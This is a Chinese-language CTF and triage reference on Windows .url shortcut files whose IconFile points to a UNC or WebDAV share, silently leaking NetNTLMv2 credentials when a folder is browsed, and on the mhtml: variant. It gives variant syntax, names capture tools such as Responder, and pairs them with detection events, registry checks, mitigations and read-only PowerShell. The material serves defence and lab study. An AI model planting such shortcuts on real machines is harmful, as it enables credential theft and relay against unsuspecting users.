---
title: "CTF Misc - .url 快捷方式与 UNC 触发"
categories: ["misc"]
topics: ["InternetShortcut INI", "IconFile UNC", "WebClient/WebDAV", "强制认证", "NetNTLM 泄露"]
signals: ["文件是 [InternetShortcut] 段的 INI 文本", "IconFile 指向 \\\\HOST\\share 形式的 UNC", "URL= 值以 mhtml: 或 http 开头", "explorer.exe 向 445 或 139 发起连接", "4624 类型 3 且认证包为 NTLM", "WebClient 服务被启动（System 日志 7036）", "文件夹一打开就出现出网，无需双击", "同一目录里混有 .library-ms 与 .url"]
load_when: "拿到 .url 快捷方式样本、看到 IconFile 指向 UNC、或需要判断浏览器/资源管理器在什么条件下会对远程共享发起 NTLM 认证时加载本文。"
---

# CTF Misc - .url 快捷方式与 UNC 触发

> **适用版本**：Windows 10 20H2 – Windows 11 25H2（含 24H2/25H2 的 SMB 默认值变更）；SMB 1/2/3 客户端；WebClient 服务随系统版本启用
> **最后更新**：2026-12-14
> **覆盖**：`.url` 的 INI 与属性集结构、`IconFile` 的图标提取路径、WebClient/WebDAV 的 UNC 回退、4624 类型 3 与 SMB 签名/NTLM 策略的认证残留
> **参考**：MITRE ATT&CK T1187、Microsoft SMB 安全文档与 MSRC 公告、Check Point 对 CVE-2024-38112 的分析、WebDAV RFC 4918
> **边界**：`knowledge/reverse-library-ms-delivery.md` 讲 `.library-ms`/`.searchConnector-ms` 的 XML 载体与库定义本身，本文只讲 `.url` 的 INI 结构、图标提取与 UNC 认证触发；MOTW 与受保护视图见 `knowledge/misc-windows-motw.md`。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- 文件小到几百字节、内容是 INI：`[InternetShortcut]` 段 + `URL=` 键，这是 `.url` 的最小结构；`IconFile=`、`IconIndex=`、`WorkingDirectory=`、`HotKey=` 都是可选键。
- 第二个段 `[{000214A0-0000-0000-C000-000000000046}]` 是 InternetShortcut 的属性集，常见 `Prop3=19,2`；值随 Windows 版本变化，不必逐字节复刻，但段存在说明是资源管理器/IE 生成的。
- `IconFile` 为 `\\HOST\share\name.ico`：UNC 图标，资源管理器在**显示文件列表**时就会去取，不需要双击。
- `IconFile` 为 `\\HOST@80\DavWWWRoot\name.ico` 或 `\\HOST@SSL@443\...`：WebDAV 形式的 UNC，只有 WebClient 服务在跑才解析。
- `URL=` 以 `mhtml:` 开头：shell 会走 `mhtml:` 协议处理器而不是默认浏览器，这是 CVE-2024-38112 的手法（2024-07 修补后收窄）。
- 网络侧：`explorer.exe` 作为 `Image` 向 445/139 建连（Sysmon 3），或 `WebClient` 向 80/443 建连；目标主机名是随机串或公网 IP。
- 认证侧：4624 的 `Logon Type = 3`、`Authentication Package = NTLM`、`Workstation Name` 为空、`Source Network Address` 是外部地址；失败对应 4625。
- 服务侧：System 日志 7036 出现「WebClient 服务已进入 正在运行 状态」，而该服务默认是手动启动。
- 目录侧：同一目录里出现 `.url` + `.library-ms` + `.searchConnector-ms` 组合，是「浏览即触发」的典型投放包。
- 会话侧：用户只是打开了一个文件夹、没有任何点击，就出现 SMB 连接与凭据外发。

## 核心知识点

### .url 的 INI 结构与属性集段

- `.url` 是纯文本 INI，由 shell 的 InternetShortcut 处理器（`shdocvw.dll`/`ieframe.dll` 提供的 shell 扩展）解析，不是二进制 `.lnk`。
- `[InternetShortcut]` 段的核心键：`URL=`（必填，目标）、`IconFile=`（图标来源，可为绝对路径、UNC、HTTP URL）、`IconIndex=`（图标序号，`0` 起，负值表示资源 ID）、`WorkingDirectory=`（工作目录）、`HotKey=`（全局热键）。
- 属性集段的名字是固定 GUID `{000214A0-0000-0000-C000-000000000046}`（`FMTID_Intshcut`），里面按 `Prop<id>=<type>,<value>` 存属性；`Prop3` 常见值为 `19,2`。
- 解析容错极高：未知键被忽略、缺 `URL=` 时双击无反应、`IconFile=` 写成不存在的路径也只是显示默认图标——这让「半成品」样本也能用于探测。
- 与 `.lnk` 的区别：`.lnk` 是二进制 shell link，可带 `LinkInfo` 与 `ExtraData` 块；`.url` 只有文本，静态可读性极强，检测面也更集中在几个键值上。
- 与 `.website` 的区别：`.website` 是「固定站点」（pinned site）格式，结构相近但多用于把站点固定到任务栏；两者都基于 InternetShortcut 处理器，行为相近。
- 文本编码：资源管理器写 UTF-8 或 ANSI 均可，`URL=` 里的非 ASCII 会被百分号编码；检测时先按 UTF-8 读，失败再按 GBK/ANSI 回退。

### IconFile 的解析路径：图标提取与 SMB 回退

- 资源管理器渲染文件列表时，对每个文件调用 shell 的图标接口（`IShellIcon`/`IExtractIcon`），InternetShortcut 处理器据此解析 `IconFile` 并调用 `PrivateExtractIconsW` 之类 API 取图标。
- 若 `IconFile` 是 UNC，取图标就变成一次文件打开：先是 SMB（445），失败再试 NetBIOS 会话服务（139），再失败才轮到 WebDAV（若 WebClient 在跑）。这就是「浏览即认证」的根因。
- 认证发生在 `CreateFile`/`NtCreateFile` 层，用的是当前登录用户的凭据：域环境优先 Kerberos（有 SPN 时），否则 NTLM；`LocalAccountTokenFilterPolicy` 只影响本地账户的远程管理，不影响这条路径。
- 图标缓存会抑制重复触发：`%LOCALAPPDATA%\Microsoft\Windows\Explorer\iconcache_*.db` 按文件路径与修改时间缓存，命中缓存就不再打开远程路径。`ie4uinit.exe -show` 可重建，实验时先清缓存。
- 图标格式要求：必须是 `.ico`（或可被 `ExtractIcon` 识别的 PE 资源）；内容不是图标只影响显示，不影响已经发生的认证——这一点常被误判成「没打通」。
- 触发时机差异：图标视图与详细信息视图都可能触发（详细信息视图也显示小图标），但「平铺/内容」视图更容易一次取多个；关闭「显示文件图标」的极端配置下不触发。
- 该路径的隐蔽性来自「用户什么都没点」：只要文件夹被展示，请求就发出，因此检测侧不能只盯进程创建，必须看 `explorer.exe` 的出网。
- `IconIndex` 为负值（如 `-100`）时按资源 ID 解析，取不到就回退默认图标；恶意样本常用 `IconIndex=1` 或省略。

### WebClient 与 UNC-over-HTTP 的前提

- WebClient 是 WebDAV 重定向器，把 `\\HOST@80\DavWWWRoot\path` 这类 UNC 映射成 HTTP 请求；没有它，UNC 只能走 SMB。
- 服务名 `WebClient`，可执行体是 `%SystemRoot%\System32\svchost.exe -k LocalService`；默认启动类型为手动（`Start=3`），被访问时由 SCM 拉起，也可被显式 `net start webclient` 启动。
- 注册表：`HKLM\SYSTEM\CurrentControlSet\Services\WebClient\Parameters` 下 `BasicAuthLevel`（0=禁用基本认证，1=仅 SSL，2=允许明文）、`FileSizeLimitInBytes`（默认 50000000 字节）、`SupportLocking`（是否支持 WebDAV 锁）。
- 网络提供程序顺序：`HKLM\SYSTEM\CurrentControlSet\Control\NetworkProvider\Order\ProviderOrder` 必须包含 `webclient`，否则 UNC 解析根本不会走到 WebDAV。
- 语法要点：`\\HOST@80\DavWWWRoot\` 显式指定 80 端口；`\\HOST@SSL\DavWWWRoot\` 走 443（证书名要与 HOST 匹配）；不带 `@` 的 `\\HOST\share` 默认按 SMB 解析。
- 出网策略：企业出口通常只放 80/443，因此 WebDAV 是「445 被拦后的第二条路」；反之若 WebClient 被禁用，只剩 SMB 一条。
- 认证协商：WebDAV 先发匿名请求，收到 401 后再用当前凭据做 NTLM/Negotiate；抓包能看到两段式，`Authorization: NTLM <base64>` 里的 challenge/response 就是可离线破解的 NetNTLMv2。
- 回退链是可观测的：Sysmon 3 里先 445 超时、再 139、再 80/443，时间差与目标端口序列本身就是判据。

### 时效性：当前版本窗口与失效分层

| 状态 | 判定 | 年份/版本锚点 |
| --- | --- | --- |
| 仍然成立 | `.url` 的 INI 结构与 InternetShortcut 处理器未变，`IconFile` 仍会在图标提取时被打开 | Windows 10 20H2 – 11 25H2 |
| 仍然成立 | 445 出网可达时，UNC 图标仍会带出当前用户的 NetNTLMv2 | 2026 年仍可复现 |
| 条件可用 | 445 被出口拦截后，只有 WebClient 在跑且 `ProviderOrder` 含 `webclient` 时才回退到 WebDAV | 默认手动启动 |
| 条件可用 | `URL=mhtml:` 经协议处理器拉起 IE 的路径在 2024-07 修补后收窄，未打补丁的镜像仍可复现（CVE-2024-38112） | 2024-07 |
| 窗口收窄 | Windows 11 24H2 起 SMB 客户端默认强制签名，阻断面变小但**不阻止**凭据泄露；NTLM 可通过策略关闭 | 24H2 / Server 2025 |
| 窗口收窄 | 图标缓存与「详细信息」视图的普及让重复触发率下降，首次浏览仍会触发 | 2023 后 |
| 已失效 | 靠 `.url` 直接执行代码（无中间宿主）的想法：它只是 URL 指针，执行必须借道协议处理器或宿主 | 一直如此 |
| 仅历史题 | 依赖 SMB1 与 NetBIOS 名称解析的老式投毒链（现代网络已默认关闭 SMB1） | 2017 前 |

- 版本陷阱：`ProviderOrder` 里 `webclient` 的位置决定回退顺序，缺失即完全不走 WebDAV；`BasicAuthLevel` 决定是否允许明文基本认证，与 NTLM 泄露无关。
- 判断某台机器今天还能不能打通，只读四项：`Get-Service WebClient` 的启动类型与状态、`ProviderOrder`、`Get-SmbClientConfiguration` 的签名与 NTLM 相关项、出口 445 是否可达。
- 2025–2026 的趋势是「把 `.url` 当 URL 载体」而不是「把 `.url` 当可执行文件」：载体本身无害，危害在 `URL=` 指向的处理器。

### 与 .website/.library-ms/.searchConnector-ms 的差异

- `.website`：同样是 InternetShortcut 风格的 INI，用于「固定站点」，打开后由浏览器加载 `URL=`；差异在于它常出现在任务栏固定项与开始菜单，触发点更靠用户交互。
- `.library-ms`：XML，描述一个库（`<libraryDescription>` → `<searchConnectorDescriptionList>` → `<simpleLocation><url>`）；打开库时资源管理器解析 `<url>`，若是 UNC 就发起认证。CVE-2025-24054 走的是这条（2025-03 修补）。
- `.searchConnector-ms`：XML，描述搜索连接器（`<searchConnectorDescription>` → `<locationProvider><url>`），在「此电脑」里显示为一个搜索位置，双击即触发。
- 触发时机差异：`.url` 靠**图标提取**（浏览即触发）；`.library-ms` 靠**打开库**；`.searchConnector-ms` 靠**双击连接器**；三者中 `.url` 最不需要交互。
- 检测差异：`.url` 是文本 INI，正则即可；后两者是 XML，需要按命名空间解析，且允许属性式写法（`<url value="...">` 与 `<url>...</url>` 并存）。
- 组合投放：同一压缩包里放三种文件，利用不同触发点提高「总有一个被点到」的概率；检测时应按「目录级组合」而不是单文件告警。
- 与 `.lnk` 的差异：`.lnk` 可携带 `IconLocation` 与 `Arguments`，能力更强但二进制、易被 EDR 重点解析；`.url` 的文本形态反而更容易躲过只看二进制的规则。

### 认证残留：4624 类型 3 与 SMB 签名/NTLM 策略

- 4624 `Logon Type = 3`（网络登录）是这条链的核心事件：`Authentication Package: NTLM`、`Workstation Name` 常为空、`Source Network Address` 指向攻击者、`Logon Process: NtLmSsp`。
- 4625 是失败侧：如果目标关闭或凭据被拒，能看到 `Status: 0xC000006D`（用户名或密码错误）或 `0xC000015B`（登录类型未授予）。
- 5140/5145（需开启「对象访问 → 审核文件共享」）给出共享名与访问的文件；5145 的 `Relative Target Name` 常就是 `icon.ico`。
- 4776（域控侧凭据验证）能给出 `Package Name: NTLM` 与账户名，是跨主机关联的关键。
- SMB 签名：Windows 11 24H2 起客户端默认要求签名，**阻断的是中继**（攻击者不能把截获的会话转投到另一台服务器），**不阻断** NetNTLMv2 被截获离线破解。
- NTLM 策略：`HKLM\SYSTEM\CurrentControlSet\Control\Lsa\MSV1_0\RestrictSendingNTLMTraffic`（0=允许，1=审计，2=阻止出站 NTLM）、`RestrictReceivingNTLMTraffic`、`AuditReceivingNTLMTraffic`；配置为 2 时整条链在认证阶段就断。
- 出口控制：真正的边界是防火墙——阻止 445/139 出网、只允许 80/443 走代理，能把「浏览即认证」压到 WebDAV 一条路上，再单独管控。
- 事件关联顺序：先 7036（WebClient 启动）→ 再 4624 类型 3 → 再 5140/5145；只有 4624 没有 5140 说明认证成功但共享访问被拒（权限或共享名错误）。

## 攻击链与解题流程

### Step 1：读 INI 与关键键

**目的**：拿到 `URL`、`IconFile`、`IconIndex` 三个决定性键，判断是「拉远程内容」还是「拉远程图标」。

**命令**：

```powershell
Get-Content .\sample.url -Encoding utf8
# 逐键取
$ini = Get-Content .\sample.url -Raw
$ini -split "`r?`n" | Where-Object { $_ -match '^(URL|IconFile|IconIndex|WorkingDirectory)=' }
```

**失败分支**：`Get-Content` 报「找不到路径」→ 实际是 `.url` 被隐藏扩展名显示成 `sample.url.txt`，用 `Get-ChildItem -Force` 看真实名；输出乱码 → 文件是 ANSI/GBK 编码，改 `-Encoding default` 再读；没有 `[InternetShortcut]` 段 → 不是 `.url`，转去按 `.lnk`（二进制）或 `.website` 处理。

### Step 2：判定 IconFile 的协议与主机

**目的**：区分 SMB UNC、WebDAV UNC、HTTP URL、本地路径四种形态，决定后续观察哪条链。

**命令**：

```powershell
reg query "HKLM\SYSTEM\CurrentControlSet\Services\WebClient" /v Start
reg query "HKLM\SYSTEM\CurrentControlSet\Control\NetworkProvider\Order" /v ProviderOrder
Get-Service WebClient | Select-Object Name, Status, StartType
Get-SmbClientConfiguration | Select-Object RequireSecuritySignature, EnableSecuritySignature
```

**失败分支**：`reg query` 返回「系统找不到指定的注册表项或值。」→ WebDAV 未配置，只可能走 SMB；`ProviderOrder` 里没有 `webclient` → 就算服务在跑也不会解析 `@80` 形式的 UNC；`Get-SmbClientConfiguration` 报「找不到 cmdlet」→ 系统太旧或模块缺失，改查 `HKLM\SYSTEM\CurrentControlSet\Services\LanmanWorkstation\Parameters`。

### Step 3：确认触发面（浏览即触发）

**目的**：验证是否无需双击、仅打开文件夹就会出网，并排除图标缓存造成的假阴性。

**命令**：

```powershell
ie4uinit.exe -show
$before = Get-Date
# 打开包含样本的目录（只读，不执行样本）
Start-Process explorer.exe -ArgumentList "/select,`"$PWD\sample.url`""
Start-Sleep -Seconds 5
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 60 |
  Where-Object { $_.TimeCreated -gt $before -and $_.Id -in 1,3,11 } |
  Select-Object TimeCreated, Id, @{n='Msg';e={$_.Message.Substring(0,120)}}
```

**失败分支**：没有任何事件 → 图标已缓存或视图不显示图标 → 删 `%LOCALAPPDATA%\Microsoft\Windows\Explorer\iconcache_*.db` 后重启资源管理器；有 3 但没有 1 → 出网由 `explorer.exe` 发起属正常，注意 `Image` 字段确实是 `explorer.exe` 而不是 `dllhost.exe`；`0x80070005`（拒绝访问）→ 目录 ACL 限制，换到用户目录再试。

### Step 4：在实验网里观察认证

**目的**：确认确实带出 NetNTLMv2，并记录两段式协商；只在隔离的实验网进行，不在生产网触发。

**命令**：

```powershell
# 实验网侧：先用只读方式确认目标可达
Test-NetConnection 10.0.0.10 -Port 445
Test-NetConnection 10.0.0.10 -Port 80
# 本机侧：抓 4624/4625 与 SMB 客户端事件
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4624,4625; StartTime=(Get-Date).AddMinutes(-5)} |
  Select-Object TimeCreated, Id, @{n='Type';e={($_.Message -split "`n" | Select-String 'Logon Type').ToString()}}
```

**失败分支**：`Test-NetConnection` 报 `TcpTestSucceeded : False` → 出口阻断或主机不可达，先确认路由；有 4625 无 4624 → 认证被拒（`0xC000006D`），检查共享是否存在；只有 4624 无 5145 → 共享访问未审计或共享名错误，用 `net view \\HOST` 核对共享列表。

### Step 5：清理与复盘

**目的**：清掉样本与缓存，并把「谁触发、连了哪、认证成功与否」串成时间线。

**命令**：

```powershell
Remove-Item .\sample.url -Force
Get-ChildItem "$env:LOCALAPPDATA\Microsoft\Windows\Explorer" -Filter "iconcache_*.db" |
  Select-Object Name, Length, LastWriteTime
Get-WinEvent -LogName System -MaxEvents 200 |
  Where-Object { $_.Id -eq 7036 -and $_.Message -match 'WebClient' } |
  Select-Object TimeCreated, Message
```

**失败分支**：`Remove-Item` 报 `0xC0000043`（共享冲突）→ 资源管理器仍持有句柄，关掉对应窗口或重启 `explorer.exe` 再删；`iconcache` 列出但时间不变 → 缓存未重建，说明图标仍会命中缓存，实验结论要标注「可能假阴性」。

## 常见变体与绕过

### 变体 1：IconFile 走 SMB

机制差异：最直接的 UNC 图标，445 可达即触发。检测差异：Sysmon 3 里 `Image=explorer.exe`、`DestinationPort=445`，4624 类型 3 紧跟其后。

### 变体 2：IconFile 走 WebDAV

机制差异：`\\HOST@80\DavWWWRoot\x.ico`，把认证压到 HTTP 上，绕开 445 出口封禁。检测差异：7036 出现 WebClient 启动、80/443 出网、`Authorization: NTLM` 头。

### 变体 3：URL 指向远程 HTML

机制差异：`URL=http://HOST/a.html`，双击后由默认浏览器拉取，图标只是诱饵。检测差异：进程树是 `explorer.exe → msedge.exe/chrome.exe`，出网在浏览器进程。

### 变体 4：URL 用 mhtml:

机制差异：`URL=mhtml:http://HOST/a!x-usc:http://HOST/a`，shell 走协议处理器拉起 IE 内核，绕开默认浏览器（CVE-2024-38112）。检测差异：`explorer.exe → iexplore.exe` 的父子链，`iexplore.exe` 在 Win11 22H2+ 上本不该存在。

### 变体 5：只有 IconIndex 没有 IconFile

机制差异：省略 `IconFile` 时用默认图标，不触发任何远程请求，属于「干净样本」。检测差异：无出网、无事件，是负样本，用来校准规则误报。

### 变体 6：IconFile 指本地路径

机制差异：`IconFile=C:\Windows\System32\shell32.dll` + `IconIndex=3`，纯本地取图标。检测差异：无网络行为，仅文件读取，适合做「正常快捷方式」的对照。

### 变体 7：与 .library-ms 组合

机制差异：目录里同时放 `.url`（浏览触发）与 `.library-ms`（打开库触发），提高命中率。检测差异：两种触发点产生不同事件序列，需要按文件类型分桶。

### 变体 8：URL 用 file:// 指向本地

机制差异：`URL=file:///C:/Windows/System32/calc.exe`，双击等价于打开本地文件，用于「用户点一下」的社工链。检测差异：无出网，进程树是 `explorer.exe → calc.exe`，属本地执行。

### 变体 9：属性集段做指纹

机制差异：在 `[{000214A0-...}]` 段写入特定 `Prop` 值作为「样本家族标记」，不影响行为。检测差异：静态侧可据此聚类，但值可随意改，不能当 IOC。

### 变体 10：编码与 BOM 变形

机制差异：UTF-16 LE 带 BOM、或 `URL=` 里用百分号编码隐藏主机名，规避按行匹配。检测差异：先统一解码再提取；`%2f%2f` 解码后是 `//`，`URL=%6dhtml%3a...` 解出 `mhtml:`。

## 工具与脚本模板

| 工具 | 用途 | 关键点 |
| --- | --- | --- |
| `Get-Content` | 读 INI 原文 | `-Encoding utf8` 失败再试 `default` |
| `reg query` | 读 WebClient 与 ProviderOrder | 区分服务键与参数键 |
| `Get-Service` | 看 WebClient 启动类型 | 默认手动，运行中即被人为拉起 |
| `Get-SmbClientConfiguration` | 签名与 NTLM 相关项 | 24H2 起签名为默认 |
| `Test-NetConnection` | 验证 445/139/80/443 可达 | 只读，适合先探路 |
| `ie4uinit.exe -show` | 重建图标缓存 | 消除假阴性 |
| `net view \\HOST` | 枚举共享 | 只读，验证共享名 |
| `Responder` | 实验网侧捕获 NetNTLMv2 | 仅在隔离实验网使用 |
| `Wireshark` | 看两段式协商 | 过滤 `ntlmssp` 或 `smb2` |
| `Sysmon` | 进程/网络/文件事件 | 重点 1、3、11 |
| `YARA` | 匹配 `IconFile=\\\\` 与 `mhtml:` | 与文件哈希互补 |
| `LinkSiren` | 生成 `.url`/`.library-ms` 测试样本 | 仅实验网，参数以 `--help` 为准 |

只读脚本：解析 `.url` 的键值，标注每个远程引用的协议形态，并给出该机器上的回退链预判。

```powershell
# 用法: .\inspect_url.ps1 .\sample.url
param([Parameter(Mandatory)][string]$Path)
$ini = @{}
foreach ($line in Get-Content $Path -Encoding utf8) {
    if ($line -match '^\s*([^=;\[\]]+?)\s*=\s*(.*)$') { $ini[$Matches[1]] = $Matches[2] }
}
$ini.GetEnumerator() | Sort-Object Name | Format-Table -AutoSize

$icon = $ini['IconFile']
$kind = switch -Regex ($icon) {
    '^\\\\[^\\]+@SSL' { 'webdav-443' }
    '^\\\\[^\\]+@80'  { 'webdav-80' }
    '^\\\\'           { 'smb-unc' }
    '^https?://'      { 'http' }
    '^[A-Za-z]:\\'    { 'local' }
    default           { 'none' }
}
$web = Get-Service WebClient -ErrorAction SilentlyContinue
$order = (Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\NetworkProvider\Order' -ErrorAction SilentlyContinue).ProviderOrder
[pscustomobject]@{
    IconKind       = $kind
    WebClientState = $web.Status
    WebClientStart = $web.StartType
    ProviderHasWeb = $order -split ',' -contains 'webclient'
    UrlKind        = if ($ini['URL'] -match '^mhtml:') { 'mhtml-moniker' } elseif ($ini['URL'] -match '^https?://') { 'http' } else { 'other' }
}
```

## 易错点与验证

| 现象 | 原因 | 验证方式 |
| --- | --- | --- |
| 打开文件夹没有任何出网 | 图标已缓存，或视图不显示图标 | 清 `iconcache_*.db` 后重试，并确认视图类型 |
| 有 4624 但没有 5140/5145 | 共享访问未开启审核，或共享名错误 | `net view \\HOST` 与审核策略对账 |
| `@80` 形式 UNC 完全没反应 | `ProviderOrder` 里没有 `webclient` | `reg query ...\NetworkProvider\Order` |
| WebClient 已启动但仍走 445 | UNC 不带 `@80`，默认按 SMB 解析 | 看 `IconFile` 是否显式带端口 |
| 4625 报 `0xC000006D` | 共享不存在或凭据被拒 | 在目标侧确认共享与账户 |
| 4625 报 `0xC000015B` | 该账户未被授予网络登录权 | 检查「拒绝从网络访问此计算机」策略 |
| 图标显示成白纸但认证已发生 | `IconFile` 不是合法 `.ico` | 看网络事件时间戳，别以显示结果判断 |
| 24H2 上中继失败但哈希仍泄露 | SMB 签名只挡中继，不挡截获 | 用 `Responder` 侧日志确认是否收到 challenge/response |

## 进阶方向

- 在隔离实验网里对比 445、139、WebDAV 三条回退链的耗时时序，量化出口策略对触发成功率的影响。
- 研究 `iconcache_*.db` 的键结构，找出「改了文件但缓存仍命中」的条件，写成一键清理脚本。
- 复现 CVE-2024-38112 的 `.url + mhtml:` 链（仅限实验网与已授权环境），确认 2024-07 补丁在哪个环节收窄。
- 把只读脚本扩成目录级扫描：批量提取 `IconFile` 主机并去重，输出「待封禁主机」列表。
- 对比 `.url`、`.website`、`.library-ms`、`.searchConnector-ms` 四类载体的触发时机，做一张「交互量 vs 事件序列」矩阵。
- 研究 `RestrictSendingNTLMTraffic=2` 下这条链的错误码与事件差异，验证「策略阻断」与「网络阻断」的日志区分。

## 参考来源

- [MITRE ATT&CK T1187 — Forced Authentication](https://attack.mitre.org/techniques/T1187/)（访问于 2026-12-14）
- [MITRE ATT&CK T1204.002 — User Execution: Malicious File](https://attack.mitre.org/techniques/T1204/002/)（访问于 2026-12-14）
- [Check Point Research — CVE-2024-38112: 用 Internet 快捷方式复活 IE](https://research.checkpoint.com/2024/resurrecting-internet-explorer-threat-actors-using-zero-day-tricks-in-internet-shortcut-file-to-lure-victims-cve-2024-38112)（访问于 2026-12-14）
- [Microsoft MSRC — CVE-2025-24054](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-24054)（访问于 2026-12-14）
- [Microsoft Learn — SMB security enhancements](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-security)（访问于 2026-12-14）
- [RFC 4918 — HTTP Extensions for Web Distributed Authoring and Versioning (WebDAV)](https://www.rfc-editor.org/rfc/rfc4918)（访问于 2026-12-14）
- [Microsoft Learn — Shell Links](https://learn.microsoft.com/en-us/windows/win32/shell/links)（访问于 2026-12-14）
- [LinkSiren — .url/.library-ms 强制认证测试工具](https://pypi.org/project/LinkSiren)（访问于 2026-12-14）
